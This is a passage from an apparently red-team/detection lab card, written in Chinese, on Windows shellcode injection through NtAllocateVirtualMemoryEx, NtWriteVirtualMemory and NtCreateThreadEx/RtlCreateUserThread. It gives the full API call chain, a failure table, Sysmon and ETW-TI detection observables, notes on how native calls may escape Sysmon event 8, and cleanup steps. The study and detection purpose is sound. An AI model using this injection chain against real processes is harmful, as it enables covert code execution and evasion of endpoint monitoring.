## 预期行为与失败分支

正常链路：`--api ntcreatethreadex --mode rw-then-rx` 时，合并配置并校验 → 读取 `<SHELLCODE_FILE>`（1 B–16 MiB）→ `OpenProcess(0x43A)`（`openprocess.ok`）→ 映像名与 `PS_PROTECTION` 护栏、读 `target.info`/`protection.ok` → `IsWow64Process2` 双端均为 `0x8664`（`arch.ok`）→ `GetModuleHandleW("ntdll.dll")` 与逐项 `GetProcAddress`（`api.resolved`）→ `NtAllocateVirtualMemoryEx(..., PAGE_READWRITE, nullptr, 0)` 返回 `STATUS_SUCCESS` 与实际页对齐 `region_size`（`alloc.ok`）→ `NtWriteVirtualMemory` 写入全部字节并核对 `written`（`write.ok`）→ `NtProtectVirtualMemory(..., PAGE_EXECUTE_READ, &old)` 且 `old=0x04`（`protect.ok`）→ `FlushInstructionCache`（`flush.ok`）→ `NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProc, base, base, flags, 0, 0, 0, nullptr)`（`thread.created`）→ 若 `--suspend` 则 `NtResumeThread` 恢复（`thread.resumed`）→ `WaitForSingleObject(wait_ms)` 返回 `WAIT_OBJECT_0` → `GetExitCodeThread` 取码（`thread.exited`）→ `VirtualFreeEx(base, 0, MEM_RELEASE)`（`cleanup.freed`）→ 守卫关闭线程与进程句柄，进程退出 0。无害桩 `31 C0 C3` 预期让远程线程立即返回、退出码 `0x0`。`--api rtlcreateuserthread` 仅替换第 5 步为 `RtlCreateUserThread(..., CreateSuspended, ..., &hThread, &cid)`，其余顺序一致；`--mode rwx` 跳过 `NtProtectVirtualMemory` 并记 `protect.skip`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足：`OpenProcess(0x43A)` 返回 `ERROR_ACCESS_DENIED`（完整性级别更高、未具备所需特权、PPL/受保护进程） | 记 `openprocess.fail`；回退一次 `PROCESS_QUERY_LIMITED_INFORMATION` 读取映像名/保护级别以细化原因；未分配远程内存、未改目标，关闭句柄退出；本卡不做 PPL 绕过 | 4 | `E_PERM`（`openprocess.fail`） |
| PID 非法：命令行 `--pid 0/4`、当前进程 PID、非十进制或越界 | 配置合并后校验阶段拒绝，不调用 `OpenProcess` | 1 | `E_ARG`（`fatal`） |
| PID 非法：`CSKF_TARGET_PID=abc` 或 JSON `target_pid` 为负数/小数/字符串 | D02 环境变量/字段类型解析失败；不调用 `OpenProcess` | 3 | `E_VERIFY`（`fatal`） |
| 护栏命中：目标映像为系统关键进程，或 `ProcessProtectionInformation` 返回 `Type != 0` | 记 `target.reject`/`protection.reject`，不分配内存、不建线程 | 1 | `E_ARG` |
| 位数不匹配：注入端非 x64、目标为 WOW64/32 位，或 `IsWow64Process2` 失败 | `arch.fail`；在分配内存前退出 | 3（拒绝访问时 4） | `E_VERIFY` / `E_PERM` |
| `NtAllocateVirtualMemoryEx` 导出缺失（系统早于 Windows 10 1809 或导出被裁剪） | `api.fail` 后退出；不进入目标内存操作 | 3 | `E_VERIFY` |
| `NtCreateThreadEx` 按 10 参数旧原型误改、或系统签名不符 | 若传 `AttributeList` 为未初始化栈值，内核可能返回 `STATUS_INVALID_PARAMETER`；本卡固定 11 参数并传 `nullptr`，返回该状态即记 `thread.create_fail` 并释放远程页 | 3 | `E_VERIFY`（`STATUS_INVALID_PARAMETER`） |
| `NtAllocateVirtualMemoryEx` 失败：`STATUS_ACCESS_DENIED` | `alloc.fail`，关闭进程句柄退出；未写入、未建线程 | 4 | `E_PERM` |
| `NtAllocateVirtualMemoryEx` 失败：`STATUS_NO_MEMORY`/`STATUS_CONFLICTING_ADDRESSES` 等 | `alloc.fail`，`err` 记 NTSTATUS 十六进制与短名 | 2 | `E_INTERNAL` |
| `NtWriteVirtualMemory` 失败：`STATUS_ACCESS_DENIED` / `STATUS_PARTIAL_COPY` / `STATUS_INVALID_HANDLE` | `write.fail`，`rm` 析构调用 `VirtualFreeEx` 释放已分配页，关闭进程句柄 | 4 / 3 / 2 | `E_PERM` / `E_VERIFY` / `E_INTERNAL` |
| `NtWriteVirtualMemory` 返回成功但 `written < payload.size()`（短写） | `write.fail`，释放远程页，不建线程 | 3 | `E_VERIFY` |
| `NtProtectVirtualMemory` 失败（仅 `rw-then-rx`）：`STATUS_ACCESS_DENIED` 等 | `protect.fail`，页保持 `PAGE_READWRITE`（不改为 RX），立即释放并退出；不降级为在 RW 页上执行 | 4 或 3 或 2 | 按 `rcFromNtStatus` |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn`（WARN），继续建线程；x64 上一般不影响，但无法保证 CPU 不执行旧缓存 | 不改变主流程 | `WARN`，`E_OK` |
| `NtCreateThreadEx` / `RtlCreateUserThread` 失败：`STATUS_ACCESS_DENIED` | `thread.create_fail`，`VirtualFreeEx` 释放远程页，关闭进程句柄 | 4 | `E_PERM` |
| 线程创建返回 `STATUS_INVALID_PARAMETER` / `STATUS_NO_MEMORY` 等 | `thread.create_fail`，释放远程页，错误码写入 `err` | 3 / 2 | `E_VERIFY` / `E_INTERNAL` |
| 起始地址实际不可执行却建线程成功 | 原生调用可能成功但线程运行时异常终止；本卡先写并执行保护变更以降低风险，仍须看 `WaitForSingleObject`/`GetExitCodeThread` 与目标状态，不凭创建成功判读执行成功 | 线程异常时见后行 | `thread.exited` 记非 0 码 |
| `--suspend` 时 `NtResumeThread` 失败 | `thread.resume_fail`；尝试 `NtTerminateThread` 结束挂起线程，再释放远程页 | 3 或 2 或 4 | 按 `rcFromNtStatus` |
| 等待超时且线程仍运行（`WAIT_TIMEOUT`，探测 `GetExitCodeThread == STILL_ACTIVE`） | `thread.wait` WARN；**不调用 `VirtualFreeEx`**（释放正在执行的代码页会令目标崩溃），`rm.disarm()`，记 `cleanup.skip`，关闭线程与进程句柄 | 2 | `E_TIMEOUT` |
| 等待超时后探测发现线程已结束（超时边界竞态） | 按已结束路径取退出码、释放远程页；成功退出 0，日志保留 `thread.wait` WARN 与 `thread.exited` | 0 | `E_OK` |
| 线程退出码恰为 `259`（`STILL_ACTIVE`） | 存在歧义，按「仍可能运行」保守处理，跳过释放并退出 2，不误释放执行中的页 | 2 | `E_TIMEOUT` 或 `E_INTERNAL` |
| `WaitForSingleObject` 返回 `WAIT_FAILED` | 记 `thread.wait` ERROR 与 `GetLastError`；探测线程状态：已结束则清理后返回 2，仍运行则记 `cleanup.skip` 返回 2 | 2 | `E_INTERNAL` |
| 目标进程在等待期间退出 | 线程随进程终止；`VirtualFreeEx` 若失败且 `GetExitCodeProcess` 显示目标已退出，记 WARN 并按系统已回收处理退出 0；目标存活却释放失败则退出 2 | 0 或 2 | `E_OK` / `E_INTERNAL` |
| 线程退出码非 0 或桩导致目标崩溃 | 释放远程页并退出 0；`thread.exited` 记 WARN 与 `code=0x...`（如 `0xC0000005`），供排查 | 0 | `E_OK`（`WARN`） |
| shellcode 文件为空、超 16 MiB、短读或 I/O 错误 | `payload.load` 记错误，未打开进程；不存在为 1，被拒为 4，其他 I/O 为 2 | 1/2/3/4 | `E_NOT_FOUND`/`E_VERIFY`/`E_PERM`/`E_INTERNAL` |
| 配置文件错误 | 显式 `--config` 不存在或不可读退出 1；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 退出 3；字段类型不符退出 3；未知字段忽略并只记一次 `config.unknown` WARN（只计数） | 1/3 | `E_ARG`/`E_JSON`/`E_VERIFY` |
| `--selftest` | 只做参数/配置合并、桩文件读取与长度校验、日志行自检和 `ntdll` 导出解析；不调用 `OpenProcess`、不分配内存、不建线程 | 0 | `selftest.begin`/`selftest.ok` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；`--log-level ERROR` 时成功流程在 `stderr` 无输出但退出码仍为 0 | — | — |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡为静态撰写与文档核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[8_create_remote_thread/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/8_create_remote_thread/include_all.xml)、[10_process_access](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access)、[内核回调与驱动检测：ETW-TI 任务表](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md)、[遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 10（ProcessAccess）**：字段 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。本卡请求掩码 `0x43A` = `PROCESS_CREATE_THREAD`(0x2) | `PROCESS_VM_OPERATION`(0x8) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_QUERY_INFORMATION`(0x400)。判读时不要只匹配 `0x1F0FFF`/`0x1FFFFF` 等「全权限」掩码，应按「`VM_WRITE` + `VM_OPERATION` + `CREATE_THREAD` 组合出现在非调试场景」并关联同时间窗的内存与线程事件；护栏触发的 `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000) 回退会多一条事件 10。`CallTrace` 若不以 `ntdll.dll` 等系统模块开头，可作为直接系统调用类线索（本卡经 `GetProcAddress` 调用，调用栈一般落在 `ntdll`）。
- **Sysmon 事件 ID 8（CreateRemoteThread）与覆盖边界**：字段 `SourceImage`、`TargetImage`、`StartAddress`、`StartModule`、`StartFunction`（后两者为推断值）。`CreateRemoteThread` 路径通常记事件 8；`NtCreateThreadEx` 与 `RtlCreateUserThread` 绕过了 `kernel32`/`KernelBase` 层，是否产生事件 8 取决于 Sysmon 版本与驱动/ETW 关联条件，**不保证全部原生调用都覆盖**。`StartAddress` 若落在私有可执行分配区，`StartModule`/`StartFunction` 预期为空或无法解析；事件 8 缺失不能单独证明无注入，需与事件 10、内核线程遥测和内存扫描关联。
- **ETW-TI（`Microsoft-Windows-Threat-Intelligence`，GUID `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）**：受保护提供程序，普通 ETW 会话订阅返回 `ERROR_ACCESS_DENIED`，需带 ELAM 证书的 PPL 消费者或 EDR 驱动接收；库内任务表给出 Task 1 `ALLOCVM`（`REMOTE` keyword `0x4`）、Task 2 `PROTECTVM`、Task 7 `WRITEVM`（`REMOTE` keyword `0x80000`）、Task 8 `SUSPENDRESUME_THREAD`（`RESUME` keyword `0x200000`），分别对应本卡的 `NtAllocateVirtualMemoryEx`、`NtProtectVirtualMemory`、`NtWriteVirtualMemory` 与 `NtResumeThread`。线程创建本身在[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)中记为 ETW-TI `NtCreateThreadEx`（EventID 1/2/3 类），具体 Task ID 与字段名未在库内独立核对，写卡时回填；不要把它当作默认可见日志。
- **内核/常规线程创建遥测**：`Microsoft-Windows-Kernel-Process`（或内核 `PsSetCreateThreadNotifyRoutine` 类回调）可观察目标进程新增线程及其起始上下文，来源不依赖 `CreateRemoteThread` 用户态导出；库内对应检测映射的具体规则名写卡时回填。若启用 `--suspend`，线程先处于挂起态再恢复，`NtResumeThread` 在 ETW-TI Task 8 中可见。
- **内存页属性与写入痕迹**：`VirtualQueryEx` 遍历目标地址空间，`MEMORY_BASIC_INFORMATION` 的 `State`/`Protect`/`Type`/`AllocationBase` 可识别 `MEM_COMMIT` + `MEM_PRIVATE` 且带执行权限的页。`rw-then-rx` 模式写入阶段为 `PAGE_READWRITE`(0x04)，保护变更后为 `PAGE_EXECUTE_READ`(0x20)；`rwx` 模式自分配到释放一直为 `PAGE_EXECUTE_READWRITE`(0x40)。两者都不是 `MEM_IMAGE`，不进入 PEB 模块列表，不产生 Sysmon 7（`ImageLoad`），因此「无模块对应的私有可执行页」是主要内存线索；轮询扫描可能错过无害桩的短窗口，超时分支页会长期保留。
- **Sysmon 事件 ID 1 / Windows 安全 4688**：工具进程自身启动记录 `Image`、`CommandLine`（含 `--pid`、`--api`、`--mode`、`--shellcode`、`--suspend`），可与事件 10 按进程 GUID 关联。工具不向目标写文件、不建立网络连接、不写注册表、不创建服务或计划任务。
- **Sysmon 事件 ID 5 / 应用程序日志 1000（异常分支）**：若自备桩崩溃目标，目标进程终止，可能出现 Sysmon 5、Application Error 1000 与 WER 转储；转储中可见私有 RX/RWX 区与远程线程栈，本程序 `thread.exited` 给出线程退出码（如 `0xC0000005`）。
- **ATT&CK 回填**：`T1055`（Process Injection，基类；[官方页](https://attack.mitre.org/techniques/T1055/) 的 Windows 分析项 AN1399 关联 `VirtualAllocEx`/`WriteProcessMemory` 类内存操作、可疑远程线程创建与异常模块加载）。**不勾选子技术**：`T1055.002` 为 PE 映像注入、`T1055.003` 为线程执行劫持、`T1055.004` 为 APC 注入，均与「原生分配写入原始桩 + `NtCreateThreadEx`/`RtlCreateUserThread`」的 API 链不同；本卡到具体检测规则/Sigma 规则 ID 的映射写卡时回填。

## 清理与回滚

- 结束自建测试进程：测试目标只能是隔离靶场中自建的测试进程。若远程线程不返回且无法安全卸载，用 `taskkill /PID <TARGET_PID> /F`（或 PowerShell `Stop-Process -Id <TARGET_PID> -Force`）只结束已确认的测试 PID，不要按映像名批量结束系统进程；结束后目标地址空间（含残留的私有 RX/RWX 页与挂起线程）由系统回收。最稳妥的做法是直接关闭隔离虚拟机并恢复测试前快照。
- 释放远程内存与句柄：正常路径程序在退出前已执行 `VirtualFreeEx(..., MEM_RELEASE)` 并关闭线程、进程句柄；超时或线程仍活跃路径程序**有意不释放**远程内存并退出 2，须销毁测试进程或恢复快照；若工具被强行终止，已打开的句柄由系统关闭，但目标中的远程分配仍在。本卡不提供远程线程终止或卸载入口（`--suspend` 恢复失败时的 `NtTerminateThread` 仅用于清理未开始执行的挂起线程）。
- 不尝试原地卸载已执行且不返回的桩：不要对正在执行的页调用 `VirtualFreeEx`，也不要挂起线程后强行释放；唯一可靠做法是结束测试进程或销毁测试虚拟机/恢复快照。
- 删除测试文件与产物：删除隔离机 `<SHELLCODE_FILE>` 指向的桩文件、编译产生的 `NtCreateThreadEx与RtlCreateUserThread.exe` 与 `.obj`、为自检重定向的日志文件、临时 `cskf.json` 与临时测试脚本；确认工作目录与仓库中只保留本卡 Markdown，没有二进制、日志与测试脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测与快照：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>` 或恢复快照），删除采集到的 evtx 副本与转储文件；恢复快照后核对 `Get-Process` 无本卡工具与自建测试进程、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-16 需求行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-16 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：Sysmon 事件、ETW-TI 覆盖与盲区对照。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [模块化Sysmon检测配置-olafhartong](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md)：`8_create_remote_thread/`、`10_process_access/` 配置文件用于核对 `SourceImage`、`GrantedAccess`、`CallTrace` 等字段名。
- [内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md) 第 6 节：ETW-TI GUID 与 Task/Keyword 映射；[遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)：同环不可信与 ETW-TI 准入门槛。
- [进程注入家族：上游原文 ntdll_undoc.h](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/ntdll_undoc.h)：库内上游源码中 `NtCreateThreadEx` 的 11 参数原型；[RtlCreateUserThread.go](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1055/src/x64/RtlCreateUserThread.go)：库内上游源码中 `RtlCreateUserThread` 的 10 参数调用次序。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：注入检测与规则方向衔接。

### 官方文档与标准（取得日期 2026-12-22）

| 来源（发布者） | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- |
| Microsoft Learn：MEM_EXTENDED_PARAMETER structure (winnt.h) | <https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-mem_extended_parameter> | Windows 10+ / Windows Server 2016+，SDK 10.0.22621 | 结构体布局与位域 `Type: MEM_EXTENDED_PARAMETER_TYPE_BITS`，用于核对 `NtAllocateVirtualMemoryEx` 扩展参数形态 |
| Microsoft Learn：OpenProcess | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> | Windows 10/11 | 签名、请求访问掩码检查、PID 0 `ERROR_INVALID_PARAMETER`、System/CSRSS `ERROR_ACCESS_DENIED`、用完 `CloseHandle` |
| Microsoft Learn：VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / VirtualFreeEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> 等 | Windows 10/11 | 权限需求、页取整与保护常量、`MEM_RELEASE` 时 `dwSize=0`、设置可执行区域后调用方负责 `FlushInstructionCache` |
| Microsoft Learn：Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | Windows 10/11 | 访问权限位与 `THREAD_ALL_ACCESS`；Protected Processes 限制普通进程取得 `PROCESS_VM_WRITE`/`PROCESS_CREATE_THREAD` 等权限 |
| Microsoft Learn：IsWow64Process2 | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | Windows 10 1709+ | `pProcessMachine` 在非 WOW64 时为 `IMAGE_FILE_MACHINE_UNKNOWN`，`pNativeMachine` 返回本机架构 |
| Microsoft Learn：WaitForSingleObject / GetExitCodeThread / ExitThread / FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject> 等 | Windows 10/11 | 等待返回值、`STILL_ACTIVE` 歧义、线程退出语义与指令缓存刷新责任 |
| Microsoft Learn：Sysmon 事件 / Sysinternals Sysmon | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 页面版本 2026-12-22 | 事件 7/8/10/25 说明；事件 8 的 `StartAddress`/`StartModule`/`StartFunction` 推断语义；事件 10 噪声与过滤建议 |
| MSDN：保护反恶意软件服务（_PS_PROTECTION） | <https://msdn.microsoft.com/library/dn313124.aspx> | Windows 8.1+ / Windows 10/11 | `_EPROCESS.Protection` 的 `_PS_PROTECTION` 布局与非保护进程不可向受保护进程注入线程或写内存 |
| NtDoc（发布者：System Informer / phnt 文档站）：NtAllocateVirtualMemoryEx、NtWriteVirtualMemory、NtCreateThreadEx | <https://ntdoc.m417z.com/ntallocatevirtualmemoryex> ；<https://ntdoc.m417z.com/ntwritevirtualmemory> ；<https://ntdoc.m417z.com/ntcreatethreadex> | 随 Windows 10/11 phnt 头文件 | 原生导出原型、11 参数 `NtCreateThreadEx`、`THREAD_CREATE_FLAGS_CREATE_SUSPENDED` 与 NTSTATUS 返回语义（非 Microsoft 官方文档，仅作签名交叉核对） |
| MITRE ATT&CK：T1055 Process Injection | <https://attack.mitre.org/techniques/T1055/> | 页面版本 2026-12-22 | 技术定义、Windows 分析项 AN1399、子技术编号与缓解 M1040 |

未取得稳定官方结论的事项：`NtCreateThreadEx`、`NtAllocateVirtualMemoryEx`、`NtWriteVirtualMemory`、`RtlCreateUserThread` 均未由 Microsoft 作为 Win32 稳定 API 文档化，签名按 Windows SDK 10.0.22621、库内上游源码与 NT 原型资料交叉核对；Sysmon 8 对原生 `NtCreateThreadEx`/`RtlCreateUserThread` 的实际覆盖随版本与配置变化，须在隔离靶场按 D15/D16 回填；ACG/PPL 目标上各原生调用的具体返回码未做实测。

### 许可

本文与所附源码为项目原创补写内容，采用 MIT 许可。文中引用的 Microsoft 产品名称、事件编号、API 名称、结构体名、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
